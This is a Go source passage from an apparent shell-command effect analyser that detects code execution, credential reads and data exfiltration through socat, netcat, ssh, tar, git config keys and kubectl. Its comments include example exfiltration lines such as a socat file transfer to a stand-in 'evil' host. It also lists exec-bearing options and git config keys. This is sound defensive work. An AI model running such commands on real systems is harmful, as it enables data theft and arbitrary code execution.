// execTextEffect builds the CodeExec for a shell command line an option or an
// address supplies (ssh -o ProxyCommand, socat EXEC:, nc -e). The text is a
// program *plus its arguments*, which the analysis does not parse: what runs
// cannot be bounded, so the effect is the arbitrary-code-execution kind the
// knowledge base already uses for the same shape (`sort --compress-program`,
// git `--exec`) rather than the weaker process-spawn kind — a policy that
// denies code execution must see it. An unbound command text
// widens the target to ⊤ — the execution is certain, its subject is not.
func execTextEffect(text string, a Arg) engine.Effect {
	_ = a
	target := engine.ScopeTop()
	if text != "" {
		target = engine.ScopeOf(text)
	}
	return engine.Effect{
		Kind:       engine.KindCodeExec,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: false,
	}
}

// credFileEffect builds the CredAccess for a credential file an option names
// (ssh -o IdentityFile=KEY): the same effect `-i KEY` reports —
// the client reads the key to authenticate. An unbound name widens to ⊤.
func credFileEffect(target string) engine.Effect {
	t := engine.ScopeTop()
	if target != "" {
		t = engine.ScopeOf(target)
	}
	return engine.Effect{
		Kind:       engine.KindCredAccess,
		Target:     t,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: true,
	}
}

// envReadEffect builds the EnvRead of one variable an option forwards to the
// peer (ssh -o SendEnv=NAME). An empty name is the unknown-
// variable read (a `*`/`LC_*` pattern): over ⊤, so it is secret-bearing by
// construction like a bare printenv.
func envReadEffect(name string) engine.Effect {
	t := engine.ScopeTop()
	if name != "" {
		t = engine.ScopeOf(name)
	}
	return engine.Effect{
		Kind:       engine.KindEnvRead,
		Target:     t,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: true,
	}
}

// fileAddressPrefixes are the socat address types that name a local file:
// FILE:<path> opens it with fopen semantics, OPEN:<path> with open(). The
// file is read (or written) locally; it is not a network destination, and
// lowering it as one let the host grammar drop it, so a staged copy shipped
// through `socat -u FILE:/tmp/x TCP:evil:80` reported no read and formed no
// exfiltration pair.
var fileAddressPrefixes = []string{"file:", "open:"}

// fileAddress reports whether an address operand names a local file, and the
// path it names without the address-type prefix.
func fileAddress(v string) (string, bool) {
	for _, p := range fileAddressPrefixes {
		if len(v) > len(p) && strings.EqualFold(v[:len(p)], p) {
			return v[len(p):], true
		}
	}
	return "", false
}

// bareFilePath reports whether a netcat-dialect operand is a local file path
// rather than an address: socat accepts a bare path as the file address
// (`socat -u /tmp/x TCP:evil:80` is FILE:/tmp/x), and such an operand names
// no host, so the egress gate dropped it silently.
func bareFilePath(v string) bool {
	return strings.HasPrefix(v, "/") || strings.HasPrefix(v, "./") ||
		strings.HasPrefix(v, "../") || strings.HasPrefix(v, "~/")
}

// localAddressPrefixes are socat address types that name a local, non-network
// resource (a Unix socket, a pipe, a pty, a file descriptor). They are neither
// a destination nor an exec sink, and an operand of one of these types is not
// an unknown address either — it is left out of the report rather than
// reported as ⊤ egress.
var localAddressPrefixes = map[string]bool{
	"unix-connect:": true, "unix-listen:": true, "unix-client:": true,
	"unix-recvfrom:": true, "unix-recv:": true, "unix-sendto:": true,
	"unix-datagram:": true, "abstract-connect:": true, "abstract-listen:": true,
	"abstract-recvfrom:": true, "abstract-recv:": true, "abstract-sendto:": true,
	"abstract-datagram:": true, "pipe:": true, "pty:": true, "tun:": true,
	"tap:": true, "fd:": true, "stdio:": true, "exec:": true, "system:": true,
	"file:": true, "open:": true, "create:": true, "gopen:": true, "readline:": true,
	"socket-listen:": true, "gen:": true, "interface:": true, "ip4-recv:": true,
	"ip6-recv:": true, "ip-recv:": true, "ip4-recvfrom:": true, "ip6-recvfrom:": true,
	"ip-recvfrom:": true, "udp-recvfrom:": true, "udp4-recvfrom:": true,
	"udp6-recvfrom:": true, "udp-recv:": true, "rawip-recv:": true,
}

// unknownAddressType reports whether v is a socat address of an unrecognised
// TYPE: — a type name in socat's canonical upper-case spelling (letters,
// digits and hyphens) that is neither an exec, file, local nor egress type.
// socat documents dozens of address families; a new or unmodelled one must
// not turn into "no network effect". The lower-case spelling
// is deliberately not matched: `evil:4444` is a host and port.
func unknownAddressType(v string) bool {
	i := strings.IndexByte(v, ':')
	if i <= 0 {
		return false
	}
	typ := strings.ToLower(v[:i])
	for c := 0; c < i; c++ {
		ch := v[c]
		if (ch < 'A' || ch > 'Z') && (ch < '0' || ch > '9') && ch != '-' {
			return false
		}
	}
	if _, ok := execAddress(v); ok {
		return false
	}
	if _, ok := fileAddress(v); ok {
		return false
	}
	if localAddressPrefixes[typ+":"] {
		return false
	}
	return !engine.EgressProtocolPrefix(typ + ":")
}

// addressGroup is the partition of a netcat-dialect operand group by what
// each address does: egress names a destination,
// execs run a program, files read a local file, and unresolved names a
// network address whose type the analysis does not model (reported as ⊤
// egress rather than dropped).
type addressGroup struct {
	egress     []Arg
	execs      []Arg
	files      []Arg
	unresolved []Arg
}

// splitAddressGroup partitions a netcat-dialect egress operand group into
// its address kinds. Any non-netcat parameter group is returned unchanged as
// egress.
func splitAddressGroup(cmd *kb.Command, p kb.Param, group []Arg) addressGroup {
	var g addressGroup
	if cmd == nil || cmd.Dialect != kb.DialectNetcat || p.Effect.Kind != engine.KindNetEgress || len(group) == 0 {
		g.egress = group
		return g
	}
	for _, a := range group {
		if a.Literal {
			if _, ok := execAddress(a.Value); ok {
				g.execs = append(g.execs, a)
				continue
			}
			if path, ok := fileAddress(a.Value); ok {
				if path != "" {
					g.files = append(g.files, Arg{Value: path, Literal: true, Pos: a.Pos})
				}
				continue
			}
			if bareFilePath(a.Value) {
				g.files = append(g.files, a)
				continue
			}
			if unknownAddressType(a.Value) {
				g.unresolved = append(g.unresolved, a)
				continue
			}
		}
		g.egress = append(g.egress, a)
	}
	return g
}

// addressFileEffects lowers the file addresses of a netcat client to the
// reads they perform: the path is reported without the
// FILE:/OPEN: prefix so the secret-staging map and SecretPath both apply.
func addressFileEffects(files []Arg) []engine.Effect {
	out := make([]engine.Effect, 0, len(files))
	for _, a := range files {
		e, _ := uploadSourceRead(a, nil)
		out = append(out, e)
	}
	return out
}

// addressFileDerivations justifies the reads of addressFileEffects.
func addressFileDerivations(files []Arg, cmdAtom engine.Atom) []engine.Derivation {
	out := make([]engine.Derivation, 0, len(files))
	for _, a := range files {
		e := addressFileEffects([]Arg{a})[0]
		out = append(out, derive(e, []engine.Atom{cmdAtom, operandAtom(a.Value, a.Pos)}, "fs.read"))
	}
	return out
}

// addressUnresolvedEffects reports the addresses whose type the analysis
// does not model as unresolved egress (⊤), so an unrecognised socat address
// family never turns into "no network effect".
func addressUnresolvedEffects(unresolved []Arg) []engine.Effect {
	out := make([]engine.Effect, 0, len(unresolved))
	for range unresolved {
		out = append(out, engine.Effect{
			Kind:       engine.KindNetEgress,
			Target:     engine.ScopeTop(),
			Mode:       engine.ModeDirect,
			Certainty:  engine.CertaintyCertain,
			Taint:      engine.TaintBottom(),
			Reversible: true,
		})
	}
	return out
}

// addressUnresolvedDerivations justifies the unresolved egress of
// addressUnresolvedEffects.
func addressUnresolvedDerivations(unresolved []Arg, cmdAtom engine.Atom) []engine.Derivation {
	out := make([]engine.Derivation, 0, len(unresolved))
	for _, a := range unresolved {
		e := addressUnresolvedEffects([]Arg{a})[0]
		out = append(out, derive(e, []engine.Atom{cmdAtom, operandAtom(a.Value, a.Pos)}, "net.egress"))
	}
	return out
}

// addressExecEffects lowers the EXEC:/SYSTEM: address operands of a netcat
// client to the process spawn they perform.
func addressExecEffects(execs []Arg) []engine.Effect {
	out := make([]engine.Effect, 0, len(execs))
	for _, a := range execs {
		text, _ := execAddress(a.Value)
		out = append(out, execTextEffect(text, a))
	}
	return out
}

// addressExecDerivations justifies the spawns of addressExecEffects.
func addressExecDerivations(execs []Arg, cmdAtom engine.Atom) []engine.Derivation {
	out := make([]engine.Derivation, 0, len(execs))
	for _, a := range execs {
		text, _ := execAddress(a.Value)
		out = append(out, derive(execTextEffect(text, a), []engine.Atom{cmdAtom, operandAtom(a.Value, a.Pos)}, "code.exec"))
	}
	return out
}

// operationParam reports whether a positional parameter's slot carries an
// *operation* — a subcommand, a target or an archive sink — as opposed to a
// plain data path. The intrinsic ProcSpawn fallback keys on these slots being
// modelled: adding a read-only option must not suppress the "it ran" effect of
// an unmodelled subcommand, while a flag-only invocation of an
// ordinary file utility (ls -la, df -h) keeps its precise effect set.
func operationParam(p kb.Param) bool {
	if p.Kind != kb.ParamPositional {
		return false
	}
	switch p.Effect.Kind {
	case engine.KindCodeExec, engine.KindProcSpawn, engine.KindNetEgress,
		engine.KindFSWrite, engine.KindPersist, engine.KindPrivEsc:
		return true
	}
	return false
}

// hasFlagSpec reports whether a matched spec list contains want.
func hasFlagSpec(specs []string, want string) bool {
	for _, s := range specs {
		if s == want {
			return true
		}
	}
	return false
}

// sedEffects lowers GNU sed's script sub-language for one invocation: the
// SCRIPT positional (when no -e/--expression supplies it) and every -e value are
// scanned for the effect-bearing commands, and an `-f FILE` script — whose text
// the analysis cannot see — degrades the invocation to ⊤.
func sedEffects(cmd *kb.Command, rest []Arg, matches []match, cmdAtom engine.Atom, file string) ([]engine.Effect, []engine.Derivation, bool) {
	var (
		out     []engine.Effect
		ders    []engine.Derivation
		scripts []Arg
		degrade bool
	)
	for _, m := range matches {
		switch m.param.Spec {
		case "-f", "--file":
			// The whole script lives in a file: unanalysable by construction.
			degrade = true
		case "-e", "--expression":
			if !m.hasVal {
				continue
			}
			v := m.value
			v.Pos = withFile(v.Pos, file)
			scripts = append(scripts, v)
		}
	}
	if len(scripts) == 0 && len(rest) > 0 {
		// Without -e, the first operand is the script text.
		scripts = append(scripts, rest[0])
	}
	for _, sc := range scripts {
		if !sc.Literal {
			// The script text is not statically known (a variable, a command
			// substitution, an unquoted glob). It is not widened to ⊤ here: a
			// pathspec-shaped script is a globally unknown word in this
			// frontend, and widening every such invocation would make the
			// benign corpus' `grep -f <(sed s?…? f)` a false ⊤. The script's
			// effect-bearing commands are therefore unmodelled for this
			// spelling (recorded as a residual in the review report); a script
			// *file* (-f) is the unanalysable case that does degrade.
			continue
		}
		for _, c := range parseSedScript(sc.Value) {
			e, d := sedCommandEffect(c, sc, cmdAtom)
			out = append(out, e)
			ders = append(ders, d)
		}
	}
	return out, ders, degrade
}

// sedCommandEffect lowers one effect-bearing sed script command.
func sedCommandEffect(c sedScriptCommand, sc Arg, cmdAtom engine.Atom) (engine.Effect, engine.Derivation) {
	var target engine.Scope
	switch {
	case c.arg != "":
		target = engine.ScopeOf(c.arg)
	default:
		target = engine.ScopeTop()
	}
	taint := engine.TaintBottom()
	if c.kind == engine.KindFSWrite {
		taint = engine.TaintOf(engine.TaintFileSystem)
	}
	if c.kind == engine.KindFSRead && engine.SecretPath(c.arg) {
		taint = engine.TaintOf(engine.TaintFileSystem).Join(engine.TaintOf(engine.TaintSecret))
	}
	e := engine.Effect{
		Kind:       c.kind,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      taint,
		Reversible: c.kind == engine.KindFSRead,
	}
	atoms := []engine.Atom{cmdAtom, operandAtom(sc.Value, sc.Pos)}
	if c.arg != "" {
		atoms = append(atoms, engine.Atom{Kind: engine.AtomLiteral, Text: c.arg, Loc: locPtr(sc.Pos)})
	}
	return e, derive(e, atoms, ruleForKind(c.kind))
}

// declaresOperationSlot reports whether cmd declares a positional parameter
// whose slot carries an operation (a subcommand, a target, an archive sink): the
// slot the intrinsic ProcSpawn fallback is keyed on.
func declaresOperationSlot(cmd *kb.Command) bool {
	if cmd == nil {
		return false
	}
	for _, p := range cmd.Params {
		if operationParam(p) {
			return true
		}
	}
	return false
}

// declaresFSWriteParam reports whether the command's knowledge-base row
// declares a filesystem-write effect over its operands. A row whose writes all
// key on positional operands, invoked so that none bind (`rm -rf` with no
// path), leaves what the operation touches unbound (dx13).
func declaresFSWriteParam(cmd *kb.Command) bool {
	if cmd == nil {
		return false
	}
	for _, p := range cmd.Params {
		if p.Effect.Kind == engine.KindFSWrite {
			return true
		}
		for _, e := range p.Also {
			if e.Kind == engine.KindFSWrite {
				return true
			}
		}
	}
	return false
}

// localPathLabels are final labels that name a local artefact, not a remote:
// a repository directory (`repo.git`, `backup.repo`) and the ordinary file
// extensions a pathspec carries. A network subcommand's operand with one of
// them is a local path, so it names no destination.
var localPathLabels = map[string]bool{
	"git": true, "repo": true, "svn": true, "hg": true, "bzr": true,
	"darcs": true, "fossil": true,
	"md": true, "txt": true, "diff": true, "patch": true, "log": true,
	"json": true, "yaml": true, "yml": true, "xml": true, "html": true,
	"css": true, "js": true, "ts": true, "tsx": true, "jsx": true,
	"go": true, "py": true, "rb": true, "rs": true, "java": true,
	"png": true, "jpg": true, "jpeg": true, "gif": true, "svg": true,
	"pdf": true, "gz": true, "zip": true, "tar": true, "tgz": true,
	"tmp": true, "bak": true, "old": true, "conf": true, "ini": true,
	"env": true, "lock": true, "mod": true, "sum": true, "csv": true,
	"sql": true, "db": true, "pem": true, "key": true, "crt": true,
	"bin": true, "exe": true, "so": true, "dylib": true, "out": true,
	"sh": true,
	// package archives and installable artefacts: `pip install x.whl`,
	// `dpkg -i x.deb` and `gem install x.gem` name local files, not remotes.
	"whl": true, "deb": true, "rpm": true, "apk": true, "jar": true,
	"gem": true, "nupkg": true, "crate": true, "egg": true, "msi": true,
	"dmg": true, "pkg": true, "iso": true, "img": true, "war": true,
	"ear": true, "aar": true, "wasm": true, "o": true, "a": true,
}

// paramDeclaresEgress reports whether the parameter declares a network egress
// in either its primary effect or its secondary list. The value is used to
// decide whether an operand group's first remote name may stand in as the
// egress target when the host grammar rejects it; a secondary
// NetEgress needs the same treatment as a primary one, or `pip install pkg`
// would lose the registry fetch the row now declares.
func paramDeclaresEgress(p kb.Param) bool {
	if p.Effect.Kind == engine.KindNetEgress {
		return true
	}
	for _, e := range p.Also {
		if e.Kind == engine.KindNetEgress {
			return true
		}
	}
	return false
}

// pkgArchiveLabels are the final labels that name a local package archive, not
// a registry coordinate: `pip install requests.whl`, `dpkg -i x.deb`,
// `nuget add pkg.nupkg`. They are the only extensions that suppress a package
// manager's registry egress; an ordinary code/document extension
// (`Newtonsoft.Json`, `chart.js`) is part of a bare package name and stays
// remote (Issue 24).
var pkgArchiveLabels = map[string]bool{
	"whl": true, "deb": true, "rpm": true, "apk": true, "jar": true,
	"gem": true, "nupkg": true, "crate": true, "egg": true, "msi": true,
	"dmg": true, "pkg": true, "iso": true, "img": true, "war": true,
	"ear": true, "aar": true, "wasm": true, "o": true, "a": true,
	"tgz": true, "tar": true, "gz": true, "bz2": true, "xz": true,
	"zip": true,
}

// namesRemote reports whether an egress target names something that can be a
// remote: a host/URL the grammar accepted, an unresolved (top) destination, or
// a bare remote/package name. It rejects the two shapes that make a secondary
// egress a fabrication — no target at all (bottom), and a target that is a
// local artefact (`pip install requests.whl`, `pip install ./pkg`), which a
// package-manager row's *primary* write already reports.
func namesRemote(cmd *kb.Command, s engine.Scope) bool {
	if s.IsTop() {
		return true
	}
	ts := s.Targets()
	if len(ts) == 0 {
		return false
	}
	for _, t := range ts {
		if remoteCoordinateShaped(cmd, t) {
			return true
		}
	}
	return false
}

// remoteCoordinateShaped reports whether a token can name a registry
// coordinate: a package name, a scoped name (`@scope/pkg`) or a composer-style
// `vendor/package`. It rejects the shapes that can only name a local path — a
// leading separator, `./`, `../`, `~` or a drive letter — plus a final label
// that names a local artefact. A package-manager row only treats archive
// extensions as local artefacts (a dotted package id is remote); other
// dialects keep the wider local-file label set (`git clone repo.git`).
func remoteCoordinateShaped(cmd *kb.Command, s string) bool {
	if s == "" || s == "." || s == ".." {
		return false
	}
	switch {
	case strings.HasPrefix(s, "/"), strings.HasPrefix(s, "./"),
		strings.HasPrefix(s, "../"), strings.HasPrefix(s, "~"),
		strings.HasPrefix(s, "-"), strings.HasPrefix(s, "\\"):
		return false
	}
	if len(s) > 1 && s[1] == ':' {
		return false // a Windows drive letter
	}
	pkgmgr := cmd != nil && cmd.Dialect == kb.DialectPkgmgr
	if pkgmgr {
		// A URL is a remote coordinate even though it carries a scheme colon;
		// a local file: URL is not.
		if strings.Contains(s, "://") {
			return !strings.HasPrefix(strings.ToLower(s), "file://")
		}
		if strings.HasPrefix(s, "git@") {
			return true
		}
		// npm/yarn/bun/nuget version specs: `name@version` names the package
		// before the version, including `@scope/pkg@1.2.3`.
		if at := strings.LastIndexByte(s, '@'); at > 0 {
			if strings.Contains(s[:at], ":") {
				return true // scp-style git@host:repo
			}
			s = s[:at]
		}
	}
	// A colon can only introduce an scp-style remote or a drive/URL, both of
	// which the host grammar either accepts as a destination or rejects for a
	// reason of its own; it is never part of a bare registry coordinate.
	if strings.ContainsRune(s, ':') {
		return false
	}
	// `@` at position 0 is an npm scope (`@scope/pkg`); anywhere else it is
	// userinfo (`user@host`) or a pathspec like `foo/bar@baz.com`, neither of
	// which is a package name.
	if strings.IndexByte(s, '@') > 0 {
		return false
	}
	if i := strings.LastIndexByte(s, '.'); i > 0 {
		label := strings.ToLower(s[i+1:])
		if pkgmgr {
			if pkgArchiveLabels[label] {
				return false
			}
		} else if localPathLabels[label] {
			return false
		}
	}
	return true
}

// firstRemoteOperand returns the group's first operand that names a remote
// (host-shaped, or a bare remote/package name), in command-line order.
func firstRemoteOperand(cmd *kb.Command, g []Arg) string {
	for _, a := range g {
		if !a.Literal || a.Value == "" {
			continue
		}
		if remoteCoordinateShaped(cmd, a.Value) {
			return a.Value
		}
	}
	return ""
}

// uploadSourceFlagSpecs returns the option specs whose value is the local
// payload of an upload whose source is not a positional operand (`az storage
// blob upload -f FILE`).
func uploadSourceFlagSpecs(cmd *kb.Command, ops []Arg) map[string]bool {
	if cmd == nil || len(ops) < 2 {
		return nil
	}
	word := func(i int) string {
		if i >= len(ops) || !ops[i].Literal {
			return ""
		}
		return ops[i].Value
	}
	switch cmd.Name {
	case "aws":
		// aws s3api put-object --body FILE
		if word(0) == "s3api" && word(1) == "put-object" {
			return map[string]bool{"--body": true}
		}
	case "az":
		// az storage blob upload -f FILE
		if word(0) == "storage" && word(1) == "blob" && word(2) == "upload" {
			return map[string]bool{"-f": true, "--file": true}
		}
	case "git":
		// git send-email --attach FILE
		if word(0) == "send-email" {
			return map[string]bool{"--attach": true}
		}
	}
	return nil
}

// ---------------------------------------------------------------------------
// a copy client's local destination is the write it performs
// ---------------------------------------------------------------------------

// copyClientDestSpec names, per copy client, the positional that says where the
// copy lands. The rows declare it `NetEgress` because `[user@]host:path` is an
// upload; the egress gate then drops a destination that is not host-shaped, and
// for a purely local copy that dropped operand is exactly the file the client
// creates — the FSWrite `cp DEST` reports.
var copyClientDestSpec = map[string]string{
	"scp":   "DEST",
	"rsync": "DEST",
}

// isCopyClientDest reports whether p is the destination positional of a copy
// client (scp, rsync).
func isCopyClientDest(cmd *kb.Command, p kb.Param) bool {
	if cmd == nil {
		return false
	}
	spec, ok := copyClientDestSpec[cmd.Name]
	return ok && p.Kind == kb.ParamPositional && p.Spec == spec
}

// localCopyDestWrite is the effect a copy client's non-host-shaped destination
// carries: a local FSWrite, parity with the `cp DEST` spelling.
// The egress gate established that the operand names no host, so this is never
// a fabricated remote destination, and the target is the operand scope the gate
// received (⊤ only when the operand itself is unresolved).
func localCopyDestWrite(target engine.Scope, taint engine.Taint, cert engine.Certainty) engine.Effect {
	return engine.Effect{
		Kind:       engine.KindFSWrite,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  cert,
		Taint:      taint,
		Reversible: false,
	}
}

// copyDestIsRemote reports whether a copy client's destination operand is
// spelled as a remote one. scp and rsync name a remote as
// `[user@]host:path`, `host::module` or an `rsync://` URL; a destination without
// that colon is a local path — whatever the lenient host grammar makes of a bare
// name — and an unresolved (⊤) destination cannot be proven local, so it keeps
// the egress it declared.
func copyDestIsRemote(target engine.Scope) bool {
	if target.IsTop() {
		return true
	}
	targets := target.Targets()
	if len(targets) == 0 {
		return true
	}
	for _, t := range targets {
		if strings.Contains(t, ":") {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------------------
// the secret-returning subcommand of a container client
// ---------------------------------------------------------------------------

// isSecretResourceWord reports whether res names Kubernetes secret objects:
// `secret`, `secrets` and the `secret/NAME` spelling kubectl also accepts.
func isSecretResourceWord(res string) bool {
	r := strings.ToLower(res)
	if i := strings.IndexByte(r, '/'); i >= 0 {
		r = r[:i]
	}
	return r == "secret" || r == "secrets"
}

// secretSubcommandRead is the CredAccess a container client's secret-returning
// subcommand performs. `kubectl get|describe secret…` and
// `helm get values|all` print secret material to stdout, so the subcommand is a
// credential source — the same effect the rows already declare for their
// identity subcommands (`kubectl auth`, `helm registry login`). Without it the
// pipeline's stdout carries no secret and the exfiltration detector pairs
// nothing.
func secretSubcommandRead(cmd *kb.Command, p kb.Param, group []Arg) (engine.Effect, bool) {
	if cmd == nil || len(group) == 0 || !group[0].Literal {
		return engine.Effect{}, false
	}
	res := group[0].Value
	ok := false
	switch cmd.Name {
	case "kubectl":
		// kubectl get secret [NAME], kubectl describe secret [NAME]
		if p.Spec == "get" || p.Spec == "describe" {
			ok = isSecretResourceWord(res)
		}
	case "helm":
		// helm get values REL, helm get all REL
		if p.Spec == "get" {
			ok = res == "values" || res == "all"
		}
	}
	if !ok {
		return engine.Effect{}, false
	}
	return engine.Effect{
		Kind:       engine.KindCredAccess,
		Target:     engine.ScopeOf(res),
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: kb.DefaultReversible(engine.KindCredAccess),
	}, true
}

// ---------------------------------------------------------------------------
// tar's -C/--directory is mode-dependent
// ---------------------------------------------------------------------------

// tarCreateBaseDirRead is the read a `tar -C DIR` performs in CREATE mode
// . `tar czf - -C DIR .` changes to DIR and archives its contents,
// so the option names a recursive read of DIR — not a write to it. In extract
// mode the same option is the write root and the row's declared FSWrite stands,
// so this helper only fires for a create-mode invocation.
func tarCreateBaseDirRead(cmd *kb.Command, spec string, value Arg, create bool) (engine.Effect, bool) {
	if cmd == nil || cmd.Dialect != kb.DialectTar || !create {
		return engine.Effect{}, false
	}
	if spec != "-C" && spec != "--directory" {
		return engine.Effect{}, false
	}
	target := engine.ScopeTop()
	if value.Literal && value.Value != "" {
		target = engine.ScopeOf(value.Value)
	}
	return engine.Effect{
		Kind:       engine.KindFSRead,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: true,
	}, true
}

// tarCreates reports whether the matched parameters select tar's create mode
// (`-c`/`--create`, including the POSIX first-argument bundle `tar czf …`).
func tarCreates(cmd *kb.Command, matches []match, operands []Arg) bool {
	if cmd == nil || cmd.Dialect != kb.DialectTar {
		return false
	}
	for _, m := range matches {
		if m.param.Spec == "-c" || m.param.Spec == "--create" {
			return true
		}
	}
	// The POSIX first-argument bundle spelling (`tar czf - -C DIR .`): the row
	// declares `czf`/`cf`/`c` as positional modes, so create mode is the
	// leading operand's letter set rather than a dashed flag.
	if len(operands) > 0 && operands[0].Literal {
		return tarCreateBundle(operands[0].Value)
	}
	return false
}

// tarCreateBundle reports whether a bundled first argument selects create mode:
// its letters include `c` and none of tar's other operation letters (x extract,
// t list, r append, u update, A concatenate, d diff). Modifier letters (z, j,
// v, f, p, P, a, …) are ignored, exactly as tar reads them.
func tarCreateBundle(spec string) bool {
	if spec == "" || strings.HasPrefix(spec, "-") || len(spec) > 8 {
		return false
	}
	create := false
	for _, r := range spec {
		switch r {
		case 'c':
			create = true
		case 'x', 't', 'r', 'u', 'A', 'd':
			return false
		}
	}
	return create
}

// ---------------------------------------------------------------------------
// git's exec-bearing -c configuration keys
// ---------------------------------------------------------------------------

// gitConfigExecKey reports whether a `git -c key=value` assignment names a
// configuration key whose value git runs through a shell. `man
// git-config` documents each one as a command line: core.pager is "interpreted
// by the shell", core.sshCommand/core.editor/core.fsmonitor are programs, an
// alias may be a `!` shell command, diff drivers carry `command`/`textconv`,
// filter drivers carry `clean`/`smudge`, and `include.path` pulls in a file
// whose own values apply. The returned text is the value, i.e. the command the
// key runs.
func gitConfigExecKey(cmd *kb.Command, spec string, value Arg, rest []Arg) (string, bool) {
	if cmd == nil || cmd.Name != "git" || spec != "-c" || !value.Literal {
		return "", false
	}
	key, val, ok := strings.Cut(value.Value, "=")
	if !ok {
		return "", false
	}
	trimmed := strings.TrimSpace(key)
	lowerKey := strings.ToLower(trimmed)
	if strings.HasPrefix(lowerKey, "alias.") {
		// An alias body runs only when the alias itself is the invoked
		// subcommand (git's config keys are case-insensitive; Issue 9).
		// Assigning an alias, or naming it in a later operand, runs nothing.
		name := trimmed[len("alias."):]
		if len(rest) == 0 || !rest[0].Literal || rest[0].Value == "" {
			return "", false
		}
		if !strings.EqualFold(rest[0].Value, name) {
			return "", false
		}
	} else if !execBearingConfigKey(lowerKey) {
		return "", false
	}
	return val, true
}

// execBearingConfigKey is the key vocabulary of gitConfigExecKey. Keys are
// case-insensitive, and the section/name wildcards are matched structurally so
// `alias.x`, `diff.mydriver.command` and `filter.lfs.clean` all qualify.
//
// the list is the whole family git documents as "a program to run",
// not only the core.* keys. Each of these runs the value as a program (or a
// shell command line) at some point of the operation it configures:
// credential.helper (git-credentials(7): "may also be an absolute path with
// arguments or, if preceded by !, shell commands", and credential.<url>.helper
// scopes it), core.askPass ("an external program"), gpg.program, sequencer.editor,
// core.gitProxy ("a proxy command to execute"), mergetool.<tool>.cmd ("evaluated
// in shell"), tar.<format>.command, diff.external ("using the given command"),
// filter.<driver>.process, browser.<tool>.path, sendemail.sendmailcmd and the
// instaweb.* program selection.
func execBearingConfigKey(k string) bool {
	if strings.HasPrefix(k, "alias.") && len(k) > len("alias.") {
		return true
	}
	if strings.HasPrefix(k, "diff.") && (strings.HasSuffix(k, ".command") || strings.HasSuffix(k, ".textconv")) {
		return true
	}
	if strings.HasPrefix(k, "filter.") && (strings.HasSuffix(k, ".clean") || strings.HasSuffix(k, ".smudge") || strings.HasSuffix(k, ".process")) {
		return true
	}
	if strings.HasPrefix(k, "credential.") && strings.HasSuffix(k, ".helper") {
		return true
	}
	if strings.HasPrefix(k, "mergetool.") && strings.HasSuffix(k, ".cmd") {
		return true
	}
	if strings.HasPrefix(k, "tar.") && strings.HasSuffix(k, ".command") {
		return true
	}
	if strings.HasPrefix(k, "browser.") && strings.HasSuffix(k, ".path") {
		return true
	}
	if strings.HasPrefix(k, "instaweb.") {
		return true
	}
	switch k {
	case "core.pager", "core.sshcommand", "core.editor", "core.fsmonitor",
		"core.hookspath", "include.path",
		"credential.helper", "core.askpass", "gpg.program", "sequencer.editor",
		"core.gitproxy", "diff.external", "web.browser", "sendemail.sendmailcmd":
		return true
	}
	return false
}

// wrapperOwnEffects binds a peeled wrapper's own knowledge-base effects from
// its recorded option words. The frontend peels `xargs -a FILE`
// as a wrapper and hands the binder only the payload command, so the row's own
// `-a → FSRead` was never lowered: the file xargs read was reported nowhere,
// and the payload's tainted egress formed no exfiltration pair. Only the
// wrapper's filesystem and credential effects are bound here — its privilege
// effect is wrapperElevation's decision, its environment writes are
// envAssignEffects', and the process it spawns is the payload's.
func (b *Binder) wrapperOwnEffects(kw *kb.Command, w Wrapper, stdinTaint engine.Taint, file string) ([]engine.Effect, []engine.Derivation) {
	// The normalized wrapper records its option words without individual
	// positions; the wrapper's own name word is the closest located token, so
	// every option atom cites it (the why-trace requires a located atom).
	opts := make([]Arg, len(w.Options))
	for i, o := range w.Options {
		o.Pos = w.Pos
		opts[i] = o
	}
	_, matches, _, degrade := parseArgs(kw, opts)
	var out []engine.Effect
	var ders []engine.Derivation
	cmdAtom := commandAtom(kw.Name, withFile(w.Pos, file))
	for _, m := range matches {
		switch m.param.Effect.Kind {
		case engine.KindFSRead, engine.KindFSWrite, engine.KindCredAccess:
		default:
			continue
		}
		mv := m.value
		mv.Pos = withFile(mv.Pos, file)
		atoms := []engine.Atom{cmdAtom, flagAtom(m.param.Spec, withFile(m.pos, file))}
		if m.hasVal && mv.Value != "" {
			atoms = append(atoms, operandAtom(mv.Value, mv.Pos))
		}
		effs, ds := lowerParam(kw, m.param, mv, engine.ScopeBottom(), engine.TaintBottom(), stdinTaint, atoms, false, "")
		out = append(out, effs...)
		ders = append(ders, ds...)
	}
	if degrade {
		te := topEffect(engine.ModeDirect)
		out = append(out, te)
		ders = append(ders, derive(te, []engine.Atom{cmdAtom}, "code.exec"))
	}
	return out, ders
}

// gitConfigEnvExecKey reports whether a git `--config-env=KEY=ENVVAR` option
// names an exec-bearing key: the value is read from the
// environment at run time, so the command that runs is not on the command
// line — the execution is certain and its subject is ⊤, not the KEY=ENVVAR
// text.
func gitConfigEnvExecKey(cmd *kb.Command, spec string, value Arg) bool {
	if cmd == nil || cmd.Name != "git" || spec != "--config-env" || !value.Literal {
		return false
	}
	key, _, ok := strings.Cut(value.Value, "=")
	return ok && execBearingConfigKey(strings.ToLower(strings.TrimSpace(key)))
}

// ---------------------------------------------------------------------------
// a tar option whose value is a command line
// ---------------------------------------------------------------------------

// maxOptionCommandDepth bounds the recursive analysis of a command an option
// supplies (tar --to-command='tar … --to-command=…').
const maxOptionCommandDepth = 2

// tarCommandSpecs are tar's options whose value is a command line the
// invocation runs: --to-command pipes the archive into it, --use-compress-
// program/-I filter the archive through it, and --checkpoint-action=exec=CMD
// runs CMD at each checkpoint.
var tarCommandSpecs = map[string]bool{
	"--to-command": true, "--use-compress-program": true, "-I": true,
	"--checkpoint-action": true,
}

// tarOptionCommand recovers the command text of one of tarCommandSpecs.
func tarOptionCommand(cmd *kb.Command, spec string, value Arg) (string, bool) {
